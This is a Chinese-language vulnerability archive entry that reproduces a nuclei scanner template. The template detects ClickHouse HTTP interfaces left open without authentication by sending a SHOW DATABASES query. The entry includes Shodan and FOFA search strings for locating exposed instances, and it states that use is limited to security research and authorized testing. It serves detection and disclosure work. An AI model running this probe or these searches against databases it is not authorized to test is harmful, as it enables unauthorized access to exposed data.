---
title: 'clickhouse-unauth-api: ClickHouse API Database Interface - Improper Authorization'
cve: ''
severity: 高危
type: ''
vendor: clickhouse
product: ClickHouse API Database Interface
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/clickhouse-unauth-api.yaml
biupoc_url: https://poc.biu.life/ti/xFj_mM6KsGNl8pxJvJRFi4q78UuirDZuSkidT9jfDZNsscrfT0FHeta8pZ-ILqlypwqyThAH3jF4lRNYbIlk35hjQaeRjbnjxu36e6BNVq_jCR1Pm20_MmYgjrfig9vuako
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/clickhouse-unauth-api.yaml
- https://security.snyk.io/vuln/SNYK-UNMANAGED-CLICKHOUSECLICKHOUSE-6468198
- https://www.tenable.com/plugins/was/114974
- https://nvd.nist.gov/vuln/detail/CVE-2024-22412
- https://clickhouse.com/docs/whats-new/security-changelog
---

# clickhouse-unauth-api: ClickHouse API Database Interface - Improper Authorization

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xFj_mM6KsGNl8pxJvJRFi4q78UuirDZuSkidT9jfDZNsscrfT0FHeta8pZ-ILqlypwqyThAH3jF4lRNYbIlk35hjQaeRjbnjxu36e6BNVq_jCR1Pm20_MmYgjrfig9vuako) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ClickHouse API Database Interface
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Clickhouse API Database is exposed.

## PoC

```yaml
id: clickhouse-unauth-api

info:
  name: ClickHouse API Database Interface - Improper Authorization
  author: DhiyaneshDk
  severity: high
  description: Clickhouse API Database is exposed.
  reference:
    - https://github.com/luck-ying/Library-POC/blob/master/ClickHouse%E6%95%B0%E6%8D%AE%E5%BA%93/ClickHouse%E6%95%B0%E6%8D%AE%E5%BA%93%208123%E7%AB%AF%E5%8F%A3%E7%9A%84%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE.py
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/redteam/vulnerability/unauthorized/ClickHouse%208123%E7%AB%AF%E5%8F%A3.md?plain=1
  classification:
    cpe: cpe:2.3:a:clickhouse:clickhouse:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: clickhouse
    product: clickhouse
    shodan-query: "X-ClickHouse-Summary"
    fofa-query: "X-ClickHouse-Summary"
  tags: misconfig,clickhouse,unauth,disclosure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?query=SHOW%20DATABASES"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'default'
          - 'system'
        condition: and

      - type: word
        part: header
        words:
          - 'text/tab-separated-values'

      - type: status
        status:
          - 200
# digest: 4a0a004730450220207ff6325cd9603cd52f9a025d70be35c63e0e28096f3b9a069eead345e36c9902210089b4176a0b22c49a3f4910186dc8f41549944cdba5a423afcf130998f62fe77f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_clickhouse-unauth-api-clickhouse-api-database-interface-improper-authorization.yaml`](../../pocs/2025/2025_clickhouse-unauth-api-clickhouse-api-database-interface-improper-authorization.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/clickhouse-unauth-api.yaml
- https://security.snyk.io/vuln/SNYK-UNMANAGED-CLICKHOUSECLICKHOUSE-6468198
- https://www.tenable.com/plugins/was/114974
- https://nvd.nist.gov/vuln/detail/CVE-2024-22412
- https://clickhouse.com/docs/whats-new/security-changelog
